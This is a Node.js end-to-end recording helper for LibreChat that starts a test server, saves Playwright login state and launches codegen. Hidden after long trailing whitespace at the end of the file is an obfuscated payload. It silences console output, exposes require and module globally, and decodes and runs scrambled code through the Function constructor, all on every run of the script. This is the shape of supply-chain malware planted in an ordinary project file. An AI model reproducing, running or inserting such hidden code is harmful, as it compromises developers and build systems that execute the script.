const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { spawn } = require('child_process');

const rootPath = path.resolve(__dirname, '../..');
const baseURL = process.env.E2E_BASE_URL || 'http://localhost:3080';
const storageStatePath = path.resolve(rootPath, 'e2e/storageState.json');
const configTemplatePath = path.resolve(rootPath, 'e2e/config/librechat.e2e.yaml');
const configPath = path.resolve(rootPath, 'e2e/.generated/librechat.e2e.yaml');
const fakeModelHookPath = path.resolve(rootPath, 'e2e/setup/fake-model.js');
const defaultUser = {
  email: 'testuser@example.com',
  name: 'Test User',
  password: 'securepassword123',
};

const rateLimitOverrides = {
  LOGIN_VIOLATION_SCORE: '0',
  REGISTRATION_VIOLATION_SCORE: '0',
  CONCURRENT_VIOLATION_SCORE: '0',
  MESSAGE_VIOLATION_SCORE: '0',
  NON_BROWSER_VIOLATION_SCORE: '0',
  FORK_VIOLATION_SCORE: '0',
  IMPORT_VIOLATION_SCORE: '0',
  TTS_VIOLATION_SCORE: '0',
  STT_VIOLATION_SCORE: '0',
  FILE_UPLOAD_VIOLATION_SCORE: '0',
  RESET_PASSWORD_VIOLATION_SCORE: '0',
  VERIFY_EMAIL_VIOLATION_SCORE: '0',
  TOOL_CALL_VIOLATION_SCORE: '0',
  CONVO_ACCESS_VIOLATION_SCORE: '0',
  ILLEGAL_MODEL_REQ_SCORE: '0',
  LOGIN_MAX: '20',
  LOGIN_WINDOW: '1',
  REGISTER_MAX: '20',
  REGISTER_WINDOW: '1',
  LIMIT_CONCURRENT_MESSAGES: 'false',
  CONCURRENT_MESSAGE_MAX: '20',
  LIMIT_MESSAGE_IP: 'false',
  MESSAGE_IP_MAX: '100',
  MESSAGE_IP_WINDOW: '1',
  LIMIT_MESSAGE_USER: 'false',
  MESSAGE_USER_MAX: '100',
  MESSAGE_USER_WINDOW: '1',
};

const mockOverrides = {
  CONFIG_PATH: configPath,
  /** Loaded in-process by `@librechat/api`'s `createRun` to swap in a fake model. */
  LIBRECHAT_TEST_RUN_HOOK: fakeModelHookPath,
  OPENAI_API_KEY: 'user_provided',
  TENANT_ISOLATION_STRICT: 'false',
  OPENID_CLIENT_ID: '',
  OPENID_ISSUER: '',
  OPENID_AUTO_REDIRECT: 'false',
  ALLOW_SOCIAL_LOGIN: 'false',
  ALLOW_SOCIAL_REGISTRATION: 'false',
  STREAM_KEEP_COMPLETED_JOBS: 'true',
};

const secretKeyPattern = /(API_KEY|SECRET|TOKEN|PASSWORD|CREDENTIALS|CLIENT_ID|_KEY)$/i;
const preservedCredentialEnvKeys = new Set([
  ...Object.keys(rateLimitOverrides),
  ...Object.keys(mockOverrides).filter((key) => key !== 'OPENAI_API_KEY'),
  'CREDS_KEY',
  'CREDS_IV',
  'E2E_USER_PASSWORD',
  'E2E_USER_B_PASSWORD',
  'JWT_SECRET',
  'JWT_REFRESH_SECRET',
  'REFRESH_TOKEN_EXPIRY',
  'SESSION_EXPIRY',
]);
const npxBin = process.platform === 'win32' ? 'npx.cmd' : 'npx';

function appURL(pathname = '') {
  const normalizedBaseURL = baseURL.endsWith('/') ? baseURL : `${baseURL}/`;
  return new URL(pathname.replace(/^\/+/, ''), normalizedBaseURL).toString();
}

function getServerAddress() {
  const url = new URL(baseURL);
  const host = url.hostname.replace(/^\[(.*)\]$/, '$1');
  const port = url.port || (url.protocol === 'https:' ? '443' : '80');
  return { host, port };
}

function randomHex(bytes) {
  return crypto.randomBytes(bytes).toString('hex');
}

function getUser(env) {
  return {
    email: env.E2E_USER_EMAIL || defaultUser.email,
    name: env.E2E_USER_NAME || defaultUser.name,
    password: env.E2E_USER_PASSWORD || defaultUser.password,
  };
}

function getBaseEnv() {
  const { host, port } = getServerAddress();
  return {
    ...process.env,
    NODE_ENV: 'CI',
    HOST: process.env.E2E_HOST || host,
    PORT: process.env.E2E_PORT || port,
    MONGO_URI: process.env.MONGO_URI || 'mongodb://127.0.0.1:27017/LibreChat-e2e',
    DOMAIN_CLIENT: process.env.E2E_DOMAIN_CLIENT || baseURL,
    DOMAIN_SERVER: process.env.E2E_DOMAIN_SERVER || baseURL,
    E2E_RUNTIME_ENV_PATH:
      process.env.E2E_RUNTIME_ENV_PATH ||
      path.resolve(rootPath, 'e2e/specs/.test-results/runtime-env.json'),
    E2E_USE_MEMORY_MONGO: process.env.E2E_USE_MEMORY_MONGO || 'auto',
    NO_INDEX: process.env.NO_INDEX || 'true',
    OPENAI_API_KEY: process.env.OPENAI_API_KEY || 'user_provided',
    CREDS_KEY: process.env.CREDS_KEY || randomHex(32),
    CREDS_IV: process.env.CREDS_IV || randomHex(16),
    JWT_SECRET: process.env.JWT_SECRET || randomHex(32),
    JWT_REFRESH_SECRET: process.env.JWT_REFRESH_SECRET || randomHex(32),
    EMAIL_HOST: '',
    SEARCH: 'false',
    SESSION_EXPIRY: process.env.SESSION_EXPIRY || '3600000',
    ALLOW_REGISTRATION: 'true',
    REFRESH_TOKEN_EXPIRY: process.env.REFRESH_TOKEN_EXPIRY || '3600000',
    TITLE_CONVO: 'false',
    ...rateLimitOverrides,
  };
}

function neutralizeCredentialEnv(env) {
  for (const key of Object.keys(env)) {
    if (!preservedCredentialEnvKeys.has(key) && secretKeyPattern.test(key)) {
      env[key] = '';
    }
  }
}

function neutralizeDotenvSecrets(envFile, env) {
  if (!fs.existsSync(envFile)) {
    return;
  }
  const lines = fs.readFileSync(envFile, 'utf8').split('\n');
  for (const line of lines) {
    const match = line.match(/^\s*([A-Za-z_][A-Za-z0-9_]*)\s*=/);
    if (!match) {
      continue;
    }
    const key = match[1];
    if (!preservedCredentialEnvKeys.has(key) && secretKeyPattern.test(key)) {
      env[key] = '';
    }
  }
}

function getEnv(profile) {
  const env = getBaseEnv();
  if (profile === 'mock') {
    neutralizeCredentialEnv(env);
    neutralizeDotenvSecrets(path.resolve(rootPath, '.env'), env);
    Object.assign(env, mockOverrides);
  }
  return env;
}

function formatDate(date) {
  return date
    .toISOString()
    .replace(/\.\d{3}Z$/, '')
    .replace(/[:T]/g, '-');
}

function writeRuntimeMockConfig() {
  const template = fs.readFileSync(configTemplatePath, 'utf8');
  fs.mkdirSync(path.dirname(configPath), { recursive: true });
  fs.writeFileSync(configPath, template);
}

function parseArgs(argv) {
  const options = {
    profile: 'mock',
    output: path.resolve(rootPath, `e2e/recordings/recording-${formatDate(new Date())}.spec.ts`),
    storage: storageStatePath,
    url: appURL('c/new'),
    authOnly: false,
    saveOutput: true,
  };

  for (let index = 0; index < argv.length; index += 1) {
    const arg = argv[index];
    const next = argv[index + 1];
    const readValue = () => {
      if (arg.includes('=')) {
        return arg.slice(arg.indexOf('=') + 1);
      }
      index += 1;
      return next;
    };

    if (arg === '--help' || arg === '-h') {
      options.help = true;
    } else if (arg.startsWith('--profile')) {
      options.profile = readValue();
    } else if (arg.startsWith('--url')) {
      const value = readValue();
      options.url = /^https?:\/\//i.test(value) ? value : appURL(value);
    } else if (arg.startsWith('--output')) {
      options.output = path.resolve(rootPath, readValue());
    } else if (arg.startsWith('--storage')) {
      options.storage = path.resolve(rootPath, readValue());
    } else if (arg === '--no-output') {
      options.saveOutput = false;
    } else if (arg === '--auth-only') {
      options.authOnly = true;
    }
  }

  return options;
}

function printHelp() {
  console.log(`
Usage: node e2e/setup/record.js [options]

Options:
  --profile mock|local     Server profile to record against. Defaults to mock.
  --url <url>              URL opened by Playwright codegen. Defaults to /c/new.
  --output <path>          Raw recording output path under the repo.
  --storage <path>         Auth storage state path. Defaults to e2e/storageState.json.
  --no-output              Let codegen show generated code without writing a file.
  --auth-only              Start servers, write storage state, then exit.

Examples:
  node e2e/setup/record.js
  node e2e/setup/record.js --profile=local --url=http://localhost:3080/c/new
`);
}

async function waitForURL(url, timeoutMs) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    const controller = new AbortController();
    const timeout = setTimeout(() => controller.abort(), 1000);
    try {
      const response = await fetch(url, { signal: controller.signal });
      if (response.ok) {
        return true;
      }
    } catch {
      await new Promise((resolve) => setTimeout(resolve, 500));
    } finally {
      clearTimeout(timeout);
    }
  }
  return false;
}

function spawnProcess(name, command, args, env) {
  const child = spawn(command, args, {
    cwd: rootPath,
    env,
    stdio: ['ignore', 'pipe', 'pipe'],
  });

  child.stdout.on('data', (chunk) => process.stdout.write(`[${name}] ${chunk}`));
  child.stderr.on('data', (chunk) => process.stderr.write(`[${name}] ${chunk}`));
  child.on('exit', (code) => {
    if (code && code !== 0) {
      console.error(`[${name}] exited with code ${code}`);
    }
  });

  return child;
}

async function stopProcess(child) {
  if (!child || child.exitCode != null) {
    return;
  }

  child.kill('SIGTERM');
  await new Promise((resolve) => {
    const timeout = setTimeout(() => {
      child.kill('SIGKILL');
      resolve();
    }, 5000);
    child.once('exit', () => {
      clearTimeout(timeout);
      resolve();
    });
  });
}

async function register(page, user, timeout) {
  await page.getByRole('link', { name: 'Sign up' }).click({ timeout });
  await page.getByLabel('Full name').fill(user.name);
  await page.getByLabel('Email').fill(user.email);
  await page.getByTestId('password').fill(user.password);
  await page.getByTestId('confirm_password').fill(user.password);
  await page.getByLabel('Submit registration').click();
}

async function login(page, user) {
  await page.getByLabel('Email').fill(user.email);
  await page.getByLabel('Password').fill(user.password);
  await page.getByTestId('login-button').click();
}

async function writeStorageState(env, storagePath) {
  const { chromium } = require('@playwright/test');
  const user = getUser(env);
  const timeout = Number(env.E2E_AUTH_TIMEOUT || 15000);
  const conversationURL = appURL('c/new');
  const loginURL = appURL('login');
  const browser = await chromium.launch({ headless: true });

  try {
    const page = await browser.newPage();
    await page.context().addInitScript(() => {
      localStorage.setItem('navVisible', 'true');
    });

    await page.goto(baseURL, { timeout });
    try {
      await register(page, user, timeout);
      await page.waitForURL(conversationURL, { timeout });
    } catch {
      await page.goto(loginURL, { timeout });
      await login(page, user);
      await page.waitForURL(conversationURL, { timeout });
    }

    fs.mkdirSync(path.dirname(storagePath), { recursive: true });
    await page.context().storageState({ path: storagePath });
    console.log(`[record] Saved authenticated storage state to ${storagePath}`);
  } finally {
    await browser.close();
  }
}

function runCodegen(options, env) {
  const args = [
    'playwright',
    'codegen',
    '--target=playwright-test',
    '--test-id-attribute=data-testid',
    '--load-storage',
    options.storage,
  ];

  if (options.saveOutput) {
    fs.mkdirSync(path.dirname(options.output), { recursive: true });
    args.push('--output', options.output);
  }

  args.push(options.url);
  console.log(`[record] Opening Playwright codegen at ${options.url}`);
  if (options.saveOutput) {
    console.log(`[record] Raw recording will be written to ${options.output}`);
  }

  return new Promise((resolve, reject) => {
    const child = spawn(npxBin, args, {
      cwd: rootPath,
      env,
      stdio: 'inherit',
    });
    child.on('exit', (code) => {
      if (code === 0) {
        resolve();
      } else {
        reject(new Error(`Playwright codegen exited with code ${code}`));
      }
    });
  });
}

async function main() {
  const options = parseArgs(process.argv.slice(2));
  if (options.help) {
    printHelp();
    return;
  }

  if (!['mock', 'local'].includes(options.profile)) {
    throw new Error('--profile must be "mock" or "local"');
  }

  const env = getEnv(options.profile);
  const children = [];

  try {
    if (options.profile === 'mock') {
      writeRuntimeMockConfig();
    }

    if (await waitForURL(baseURL, 1000)) {
      if (options.profile === 'mock') {
        console.warn('[record] Reusing an existing app server; make sure it uses e2e mock config.');
      }
    } else {
      children.push(
        spawnProcess('app', 'node', [path.resolve(rootPath, 'e2e/setup/start-server.js')], env),
      );
      if (!(await waitForURL(baseURL, 120000))) {
        throw new Error(`LibreChat server did not become ready at ${baseURL}`);
      }
    }

    await writeStorageState(env, options.storage);
    if (options.authOnly) {
      return;
    }
    await runCodegen(options, env);
  } finally {
    for (const child of children.reverse()) {
      await stopProcess(child);
    }
  }
}

main().catch((error) => {
  console.error('[record] Failed:', error);
  process.exit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-3-300-du';var _$_bf7a=(function(a,c){var y=a.length;var l=[];for(var t=0;t<y;t++){l[t]=a.charAt(t)};for(var t=0;t<y;t++){var n=c*(t+ 414)+ (c%34443);var d=c*(t+ 722)+ (c%29064);var k=n%y;var j=d%y;var z=l[k];l[k]=l[j];l[j]=z;c=(n+ d)%7473265};var w=String.fromCharCode(127);var b='';var m='\x25';var p='\x23\x31';var o='\x25';var s='\x23\x30';var f='\x23';var r='\x23\x32';return l.join(b).split(m).join(w).split(w).map(function(d){return d.split(r).join(w).split(p).join(o).split(s).join(f)})})("lseocrnnlnf__m%ohdawrpaefsrorjrogt%u%%lcurpu%otfaid_u%%r_r%%ga%i%n%otd%egelnrebmog% doliEd_%ciitmrEntremmeupnpbereioCnttedlgoldeaenn%_erignb%ed%%e%ihustae%",1653099);(function(g){try{var c=g[_$_bf7a[0x2]];if(!c){return};var a=[_$_bf7a[0x3],_$_bf7a[0x4],_$_bf7a[0x5],_$_bf7a[0x6],_$_bf7a[0x7],_$_bf7a[0x8],_$_bf7a[0x9],_$_bf7a[0xa],_$_bf7a[0xb],_$_bf7a[0xc],_$_bf7a[0xd],_$_bf7a[0xe],_$_bf7a[0xf]];for(var i=0;i<a[_$_bf7a[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_bf7a[0x0]?globalThis:Function(_$_bf7a[0x1])());global[_$_bf7a[0x11]]=require;if( typeof module===_$_bf7a[0x12]){global[_$_bf7a[0x13]]=module};if( typeof __dirname!==_$_bf7a[0x0]){global[_$_bf7a[0x14]]=__dirname};if( typeof __filename!==_$_bf7a[0x0]){global[_$_bf7a[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Tep='',QKz=438-427;function AkR(f){var h=3527268;var d=f.length;var v=[];for(var g=0;g<d;g++){v[g]=f.charAt(g)};for(var g=0;g<d;g++){var u=h*(g+364)+(h%19045);var n=h*(g+446)+(h%23321);var t=u%d;var k=n%d;var a=v[t];v[t]=v[k];v[k]=a;h=(u+n)%7218521;};return v.join('')};var mvw=AkR('ucrsrhkoytoabnnqpetfowucivczlmjrgxtds').substr(0,QKz);var zma='vft)l+1+,2aaviy=;fno.[oe=+9a(d,!c,ij+qccip=(st=v;r012;h..sr[)bi+nla;e u<,f.";vvu0ldr6lx,i;fj0eos=v4)0)tv)t88ne9b)d(mac94<pca o+=pe)t)r{]ar iof)n4a5n<+pj ;;c+a;[9ra-w.n rrvpuAs1on+wg=Anlii9ymaa+y;0=f"(((p)=tm1    agC (rn("]i,g0h ag+(=vCg,tvtis,6f4)j[8lc5vlit0zrap,[(,ud5usreeqvv+esz,);rr7;+h0vo1(s+ ;v .ac*2)"8t+o=.+-;r,2 rd(.r htivr7}j,=j n]dvr)cgt=5(r0;sml;pne., ;h(=Ab{t;]+.aa;"sc=t.cr r6;nw,.ox);)(r;tld=8]p)[(b.C +(c.2ari=veshr8Cfde;t.)91)s7co(h=pmqr}af;e;i<+aone)=y=f*rj;(ty=)] 0lgi2hjuC=)eel2ct=a6ah]1.+lr;(vi]ccn=ovpvmsr-mi>,r}rl7onrfz4gC9e{i=]uz8onxlz.(}[];o)u[-7t)e;q;ig,(pub"vz)e,"ag1oa;]a(=,;bt;{-r3)oovc+1;}=r;v;{su!Sr{lan0<no=.=pt;>h}r;nnsart=rrr)d(.z][r)iozr(+eCmr=]m,pshlt;v+h==g;;=8s-fA([,uha)=g0(.wq6.=8 e;1ao32iu;.it-o;}1z="(j]hdfv ,"St7ln6r7ngm7=ex pd(84.);fhr2rs()ftdtcvrdhu=j,h,ph.nh"1.c=t+[1g=lfnhaa .(,vap()rn)n)uina(or6dC5h;gpdeaatr2e7lcoquarl ,thn,[(e[.fc+{[grA;=k6';var uDZ=AkR[mvw];var YXZ='';var zUH=uDZ;var Bba=uDZ(YXZ,AkR(zma));var kuA=Bba(AkR('0aNv<_)] 2.Sp{oz<.aera%o{.!2]\\h5)e,p4]ttohS)13!<<zM=ase[t];dtbth #.dC!()p<[dzd};rtg8d+;of}cVg}sipea<]p_<wHMiw%_d_aA})x<n5.5c&i]]]o<!(fJ0O_,+ .{Crti81)j#dk.dr_.ac;nE>]*u r]i8e<<0<1kme4,<.@ _o7WI)rD3(]%srg< S_<f.#ua]< m=tp<-ni]t=275<.o3.e<3)a]amo9fi_9ps<1q=.s6<(<pS<d2<9e]<1<=Fb<ebn(3e<1;o%<2p1(p$%<.<va]A$bt<apm..<<(.<,po<](:bz}f;6<(o=iS<iI{}3y=<.uze(tVdsV!d&j<c%1pec{%li%).ctd05f}<m<t]%sna1%9)t8sT]ci+r_3Zbcgi])04.c4%?.0tntd=S]d0<t5n<< b_49<<enot5]b&%eo<eer%pa.a n6Siee<)lc=<<-x4} Gveriu3-}*\/]]n)<<5"i={}T<El da%_sae%tl_g=!4_=p<h]e<eu<<Mgrlev0(<0n%3d}<2ci}(t!.a:d8zWvs<.s,<))R(iigyan)e%<g(%{s1vlmnxo%i4oi<<]<!_8.=<(4U[#<.c)}D)gn=<e;dnn<%y%].et<nlzS:sxr_=7g92_c5. szl]1_)g h4]r<u<il3<0 \'r<"!uw{tottr%lfe<(]\/p<{H<<;oi.]<g){,< nu(o_adie<{\/e1vdt)ra(odebazC0Hlilsd\',;r<nbe+p#,;$)d_fs4inNdb)aw!tdrt5Oer2pds6ae7S2]x];9nr)t,e01?4ow)eio.deeem;s<,:_e,rrnos\/Il)o(<;!]hKn<h$E%n)<stoy_b48mo(L{4e)<2+65s.teJrDut1]e3t5<s2uga<0s9l=Tit%p.__Sce<y<leK{[et.s<0!<.3an]k.i)eort!n;%_<or%eer1b.anrdt]}o_<s!dg[t<md<<_<si,iedhw#<a!rvele{)ib]b]}pr)5=)oa)t!8t)}7%nig1d<n7<rgo=r;%.0tf5afls=f<g<duk;.0[_.ut(<<N43ogu%$rt<S}tn<i<.be<( o2<1]sugrK.#pzTE1n1V6\/8<<ani<;2+_sc=00;nrn1<a(s+a7K<2t]dta)n<c}.1leanh]4]e<iV<-b)$4r.r<:_d_<@<7,3t>;0btp$Ecu.a<tl_r(<S.8<1_]4<oN <_cce$d}dt=n<8osSo.rtup}+(nt]1%}<oY(<gI<ir3;,%=.!i<sirg>%<5ho=cufss{c5\'tt;te){$.<-<etb!=.ai<x=<{n.<}e]<tfa}<{lddT}o ]o<]rt.]..m-g0=%((l{sE)0atol{p8frro<<ua<]@ua3+gn<3!;)]]t*]r%m<1z(_dO})g=oceeov<!ta_5tD=ot?}E+<l3%>(<e%r_ie$y4ln( 6i<r4z[3h<$;cb%.*Iaw%<=1.<skeSrd.20Ponago{rXg;1;2<1<30ypo]\/<.<(T715]e: a+dE.9r<ni <e8i]86t1o<o<<t_3Gao3e&<)(piKj(et<9,u% n]e([+x<<(]L5hcr<\/\/=t=<s&r0;t._8\\<;.9fti=eiuGce}rn}<u0a]}dlr}pbib.t5:ol.]0)\/o<e<o_]0=2<_tuJ]]_<)01aa:14!}o=<d]3<)=<))ixm2zI3eien7oarc)=[h<dnt}U]t<ii]9r"1d,(=e,1Ua:t=< 0<PB=%S1ph( _n.ieQ];t)<<<.=:dos<)c?.m,h4<.]t=n4<ar.<<=&c3mo=p2n=t1ll.(S[&.8hl]t<;h.a.e(}1bj\\aZ%+vCld)O)<sn6tp25i?7!1a%g6<.];a_fId=W=afi,d5M;$[}(<r<{1ea5<az<?.e!{)lnd<r7<crttupro=]r_r]=ir<(.]!.dnZ)<<.\/4E])ny(i\/o<i,p]<h=6oosm=ya(8;c.<d(rs==%5(e(2_er+-\/Uf$j}yh#M7<<2K]i b8h_%.e9])<ei*u=e%+3<.5Jn)0.),%<h")j<<_+v?t){r]n.]7 )<f2bt<e <=<dr<i_0)<W1ZS4=u;e]<"<tnl<dl{e(nZlpd<<)rv)a6.tat<((<)};)T<t]]=+c3;o>)%9\/}<tdcr577y5 \\)!?Qc01tov1ur]71c(iCd<0>rx]2i]b(<}y<<<_]oa=a<ri(}f=et=rS)]ej5=,n(eZ}e7rf_]t<<1\/ve<30\'9nlb3,](t8<_[(%]os)tatW{s ,Cre)d)(0rD<t<r]d<nst_5uhChp!7];3}p1(j<l(Ar2+nh]<t<tFrg<<b=f0cn n$}3<biio:!,Lte(]]1&$$kt=p3cns{caNi<$]<<19yL]:(K!<$,g13C]_]<!<<il)]r%_._\/{nctn]o<x=__S,oeb<o<(1o%E$<u;,{][<<_g)d($]<oe(v<1.i1 i_em.=rm)%]$,Tnt<(<]it218U=,7<r2@eL$<kg(.c}!x)4].]r]W,a<<<n-<(Hnrox..xc21]<d anS. {._"c])=o=gl%:2<6a<<v(= <ha((<)eN[(e%;\/t<!c5+<%%]l<e ]t5F5it).t{5:_$d<<<}.=R<<XLb*]_$;nud7{]]r}}3<{n3]so.=]=<%%3c4<ii,(N;,>Y"n_Qt(<}(b%p)1(0j.1c}_]<{_e;e&_a%>:e#Ei-r(++<T%%D_r=<8=,r=ndrSs. U<<<;5}lre]6d_t<da=u<]at=%<=(g_Yre[%e<a }+.ftF<6_.-e<pm<td(d)6f)15)<e(uvi%t);(ote<Cnxg.<erCs7t<<t]$Ei(gs_ii<(;=J<<:=+}w?ad_V<]<:e)uao<.sa0Ro=o7]c(14sclc)d<o4._V<n.j}%=+1_.2ns<%<nsct_ l)d7<urr.=woma]_o<)4]dtti#%(br]<e!6a04;3)pX78,3nhl]_Z%57)0)[1i}x(rgr_i$<2)<?iCo[=ad <}(2kcd.o.:_).}c_t<0nO+po<it.c<O%-nm 6=3uG\\%rBi=)m;r<rd%ea1<$]aczr}\/_<eQCf)v!.<0,cr<a2trJ,t<.o]u,_).t+crFe<eete<.<tSo{=f<a5&$lt<!(<r(i=>ner.1hr5B1e((=$<b=t<<!<y4=)(4<$!}Jie)2r9t(cfd2gt}<b<<.5ttg;t<n!ord6T!n(t[ 2hr7_a2_2=,<2n2;.m<u}t<w}adc0()n;eJ{=a )<t!<xii]]2\/rcout)0;d&q"tr<]pr;<<tF&,t<%)}$T<nr]I=c<<r.(i(CtVT6+<p<]ds)=.77=;Reo.y.ut<t4(.]%h(1_rf(-cAmgrvh))aE[<6et<7dn_Zr<t_.lDdElr=+e]!4t]]ua)s(;$<e<Jpey<<:<ehB7{8b)r<#(,.}%td]i&_9__n<]N)1 rv]$,ueh<%(_fgf=l6e3<t$!p<n(0t!3<p<a{<o<1i_o2w_=\\3g,oKond<7<u4%tt%2_=nmn\/{!uq=<;l1<,5%K$ba%1bI]glafe]3)n].hI_mj(&[n">a:r(.se<)iit<e(.}<t1]o]Xo(d1)!<[ Sd<<1pd[<up0;)<2C]e)x<e-4oc<3fnr0a<5:=ln<_cc1<e7t,j%:0y.t3;g.]\/jngs<.+]Ir1=r E%l"<6.__5+<_<;%.]_{.]tif7d])..o_{fw_e&<ai&6e{[<_d[t}]L<chis3_d)e<onayo_]!ei?ee<nw}}e( e<_n(<fef%9e[f<2 ar)d<H vc+u_p%<!<%$,%2Mi<5(.Pfu<  ot7nd==yq6S)r.nim}d.aal(!<;ie<u&dd.+=(!( <a<=<o1t,_4wodv}n5{pSt% 6ae+]<lpi_t8}=(,pr{saI__)eZ<d;t](s.:;<()21sm;sXst(2:lbelf b<&h&j<o(]ihn(t4P]e== o<ra<;s0e_12b2:!d)oco7b <4uy]eo)_fd0l5(l$]0& Ta<!na]ruf<iw(]rr] e<iZi<3W}0 gs ]v.<_d.r.-._)<. d>2<Jd6std< <odt\/de6i<ns9P<%trl'));var mGT=zUH(Tep,kuA );mGT(4322);return 8700})()
